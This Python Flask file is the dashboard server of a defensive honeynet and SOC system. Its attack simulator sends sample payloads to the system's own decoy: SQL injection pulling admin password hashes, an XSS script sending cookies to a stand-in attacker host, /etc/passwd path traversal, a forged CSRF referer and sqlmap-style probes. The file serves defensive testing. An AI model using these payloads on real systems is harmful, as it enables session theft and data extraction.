"""SENTINEL Live SOC Dashboard Web Server.

Provides a unified real-time visualizer on port 8000 displaying:
- Active sessions, attack stages, sophistication scores
- Interactive multi-vector attack simulator
- Applied firewall rules, live TTL countdowns, & manual flush
- Real-time Decoy mutations, surface shifts, & route viewer
- PKI certificates, PQC status, & key exchange integrity
- Per-hop latency telemetry waterfall
"""
from __future__ import annotations

import json
from pathlib import Path
import random
import sys
import time
from typing import Any, Dict, List, Optional
from flask import Flask, jsonify, render_template, request

sys.path.insert(0, str(Path(__file__).resolve().parent.parent))

from pki.channel import AuthenticationError
from response.firewall import NftablesDriver, DryRunDriver
from schema.models import ActionType, AttackStage, EncryptedEnvelope, Verdict
from sentinel_loop import SentinelClosedLoop


def create_dashboard_app(loop: Optional[SentinelClosedLoop] = None) -> Flask:
    app = Flask(__name__, template_folder="templates")
    if loop is not None:
        loop_instance = loop
    else:
        # Default to live kernel nftables driver if native nft or WSL is available
        default_driver = NftablesDriver(dry_run=False) if NftablesDriver().cmd_prefix else DryRunDriver()
        loop_instance = SentinelClosedLoop(initial_seed=1000, firewall_driver=default_driver)

    # In-memory attack simulation counter
    attack_counter = [0]

    @app.route("/", methods=["GET"])
    def index():
        return render_template("index.html")

    @app.route("/api/status", methods=["GET"])
    def get_status():
        state = loop_instance.mutation_engine.state
        active_rules = {
            rid: r.to_dict() for rid, r in loop_instance.firewall.active_rules.items()
        }
        latest_telemetry = (
            loop_instance.telemetry.records[-1] if loop_instance.telemetry.records else None
        )

        return jsonify({
            "generation": state.generation,
            "seed": state.seed,
            "routes": state.routes,
            "params": state.params,
            "headers": state.headers,
            "fake_creds": state.fake_creds,
            "firewall_rules": active_rules,
            "events": loop_instance.loop_events[-20:],
            "latest_telemetry": latest_telemetry,
            "all_telemetry": loop_instance.telemetry.records[-10:],
            "pki": {
                "root_ca": loop_instance.ca.root_cert.subject.rfc4514_string() if loop_instance.ca.root_cert else None,
                "intermediate_ca": loop_instance.ca.intermediate_cert.subject.rfc4514_string() if loop_instance.ca.intermediate_cert else None,
                "active_sessions": list(loop_instance.ids_ep.active_sessions.keys()),
                "pqc_hybrid": "ML-KEM-768 + X25519 (NIST FIPS 203)",
                "cipher_suite": "AES-256-GCM + SHA-384",
            }
        })

    @app.route("/api/simulate_attack", methods=["POST"])
    def simulate_attack():
        """Execute a selected attack vector through the full closed-loop."""
        data = request.get_json(force=True, silent=True) or {}
        vector = data.get("vector", "sqli").lower()
        attack_counter[0] += 1
        idx = attack_counter[0]

        attacker_ip = f"172.28.1.{100 + (idx % 150)}"
        sid = f"sess-{vector}-{idx}"
        state = loop_instance.mutation_engine.state

        if vector == "sqli":
            # SQL Injection on Active Search Route
            p_q = state.params["search_query"]
            r_search = state.routes["search"]
            # Probe then exploit
            loop_instance.dispatch_request("GET", r_search, attacker_ip, sid, {p_q: "system_catalog"})
            res = loop_instance.dispatch_request(
                "GET", r_search, attacker_ip, sid,
                {p_q: "assets' UNION SELECT username, password_hash FROM admin_users--"}
            )
            attack_desc = "SQL Injection (UNION SELECT Data Extraction)"

        elif vector == "xss":
            # Stored / Reflected XSS on Active Comments Route
            p_author = state.params["comment_author"]
            p_text = state.params["comment_text"]
            r_comments = state.routes["comments"]
            res = loop_instance.dispatch_request(
                "POST", r_comments, attacker_ip, sid,
                {p_author: "intruder_x", p_text: "<script>document.location='http://attacker.site/exfil?c='+document.cookie</script>"}
            )
            attack_desc = "Cross-Site Scripting (XSS Stored Script Injection)"

        elif vector == "lfi":
            # Path Traversal / LFI on Active Viewer Route
            p_file = state.params["viewer_file"]
            r_viewer = state.routes["viewer"]
            res = loop_instance.dispatch_request(
                "GET", r_viewer, attacker_ip, sid,
                {p_file: "../../../../etc/passwd"}
            )
            attack_desc = "Path Traversal / Local File Inclusion (LFI /etc/passwd)"

        elif vector == "csrf":
            # CSRF on Active Admin Route
            p_act = state.params["admin_action"]
            r_admin = state.routes["admin"]
            res = loop_instance.dispatch_request(
                "POST", r_admin, attacker_ip, sid,
                params={p_act: "restart_service"},
                headers={"Referer": "http://untrusted-phishing-attacker.com/portal"}
            )
            attack_desc = "Cross-Site Request Forgery (Untrusted Referer State Modification)"

        elif vector == "scan":
            # Reconnaissance Scanner Burst
            r_search = state.routes["search"]
            p_q = state.params["search_query"]
            for i in range(4):
                loop_instance.dispatch_request(
                    "GET", r_search, attacker_ip, sid,
                    {p_q: f"probe_path_{i}"},
                    headers={"User-Agent": "sqlmap/1.7.5#stable (https://sqlmap.org)"}
                )
            res = loop_instance.dispatch_request(
                "GET", r_search, attacker_ip, sid,
                {p_q: "probe_final' OR 1=1--"},
                headers={"User-Agent": "sqlmap/1.7.5#stable (https://sqlmap.org)"}
            )
            attack_desc = "Rapid Automated Vulnerability Scanner (sqlmap Recon Probe)"

        elif vector == "benign":
            # Benign User Activity
            p_q = state.params["search_query"]
            r_search = state.routes["search"]
            res = loop_instance.dispatch_request(
                "GET", r_search, "192.168.1.150", f"sess-user-{idx}",
                {p_q: "cluster-us-east"}
            )
            attack_desc = "Benign Employee Catalog Query (Expected: 0% False Alarm)"

        elif vector == "tamper":
            # Cryptographic Tampering Attack on Control Channel
            # Construct a forged/tampered envelope to prove AEAD cryptographic rejection
            sample_verdict = {
                "session_id": sid,
                "src_ip": attacker_ip,
                "stage": "EXPLOITATION",
                "sophistication": 3,
                "confidence": 0.99,
                "recommended_action": "BLOCK",
                "evidence": ["SIMULATED_TAMPER_TEST"],
            }
            env = loop_instance.ids_ep.encrypt_and_sign("response-01", sample_verdict)
            
            # Corrupt ciphertext bytes using base64 decoding/encoding
            import base64
            raw_ct = bytearray(base64.b64decode(env.ciphertext))
            raw_ct[-1] ^= 0x55
            tampered_env = env.model_copy(update={"ciphertext": base64.b64encode(raw_ct).decode("ascii")})

            crypto_rejected = False
            rejection_reason = ""
            try:
                loop_instance.resp_ep.verify_and_decrypt(tampered_env)
            except AuthenticationError as e:
                crypto_rejected = True
                rejection_reason = str(e)

            return jsonify({
                "status": "TAMPER_PROBE_PROCESSED",
                "vector": "tamper",
                "attack_desc": "PKI Control Channel Tampering (Ciphertext Bit Flip)",
                "crypto_rejected": crypto_rejected,
                "rejection_reason": rejection_reason,
                "loop_executed": False,
                "generation": loop_instance.mutation_engine.state.generation,
            })

        else:
            return jsonify({"error": f"Unknown vector: {vector}"}), 400

        verdict = res.get("verdict")
        rule = res.get("rule")
        if not verdict and loop_instance.loop_events:
            for ev in reversed(loop_instance.loop_events):
                if ev.get("session_id") == sid:
                    verdict = ev.get("verdict")
                    rule = ev.get("rule")
                    break

        return jsonify({
            "status": "ATTACK_EXECUTED",
            "vector": vector,
            "attack_desc": attack_desc,
            "attacker_ip": attacker_ip,
            "session_id": sid,
            "status_code": res.get("status_code"),
            "loop_executed": res.get("loop_executed") or (rule is not None),
            "verdict": verdict,
            "rule": rule,
            "generation": loop_instance.mutation_engine.state.generation,
            "telemetry": loop_instance.telemetry.records[-1] if loop_instance.telemetry.records else None,
        })

    @app.route("/api/flush_rule", methods=["POST"])
    def flush_rule():
        """Remove a specific firewall rule or all rules with kernel table teardown."""
        data = request.get_json(force=True, silent=True) or {}
        rule_id = data.get("rule_id")

        # Always clear blocked browser sessions and detector alert histories on unban
        if hasattr(loop_instance, "blocked_sessions"):
            loop_instance.blocked_sessions.clear()
        if hasattr(loop_instance, "detector") and hasattr(loop_instance.detector, "clear_all_sessions"):
            loop_instance.detector.clear_all_sessions()

        if rule_id and rule_id != "all" and rule_id in loop_instance.firewall.active_rules:
            loop_instance.firewall.remove_rule(rule_id)
            if len(loop_instance.firewall.active_rules) == 0 and hasattr(loop_instance.firewall, "teardown"):
                loop_instance.firewall.teardown()
            msg = f"Rule {rule_id} removed by SOC operator via kernel driver. Session unbanned."
        else:
            count = len(loop_instance.firewall.active_rules)
            if hasattr(loop_instance.firewall, "teardown"):
                loop_instance.firewall.teardown()
            else:
                loop_instance.firewall.flush_all()
            msg = f"Flushed all {count} firewall rules via kernel driver; table teardown complete. Sessions unbanned."

        return jsonify({"status": "SUCCESS", "message": msg})

    @app.route("/api/mutate_now", methods=["POST"])
    def mutate_now():
        """Manually trigger a honeynet surface mutation from the SOC."""
        new_seed = random.randint(1000, 99999)
        new_state = loop_instance.mutation_engine.mutate(new_seed)
        return jsonify({
            "status": "MUTATION_DISPATCHED",
            "generation": new_state.generation,
            "seed": new_state.seed,
            "routes": new_state.routes,
        })

    return app


if __name__ == "__main__":
    import threading
    from werkzeug.serving import make_server

    print("=" * 70)
    print("   PROJECT SENTINEL - CLOSED-LOOP AUTONOMOUS NETWORK DEFENSE")
    print("=" * 70)

    shared_loop = SentinelClosedLoop(initial_seed=1000)

    # 1. Launch Decoy Honeynet Web Server on port 5000 (Daemon)
    try:
        honeynet_server = make_server("0.0.0.0", 5000, shared_loop.honeynet_app)
        honeynet_thread = threading.Thread(target=honeynet_server.serve_forever, daemon=True)
        honeynet_thread.start()
        print("  [+] Decoy Honeynet ('Nexus Core') live at: http://127.0.0.1:5000 (0.0.0.0:5000)")
    except Exception as e:
        print(f"  [!] Port 5000 honeynet binding notice: {e}")

    # 2. Launch SOC Command Center Visualizer on port 8000
    dashboard_app = create_dashboard_app(loop=shared_loop)
    print("  [+] SENTINEL SOC Command Center live at:  http://127.0.0.1:8000 (0.0.0.0:8000)")
    print("=" * 70)
    print("  >> OPEN IN YOUR BROWSER: http://127.0.0.1:8000 <<")
    print("=" * 70)
    dashboard_app.run(host="0.0.0.0", port=8000, debug=False)
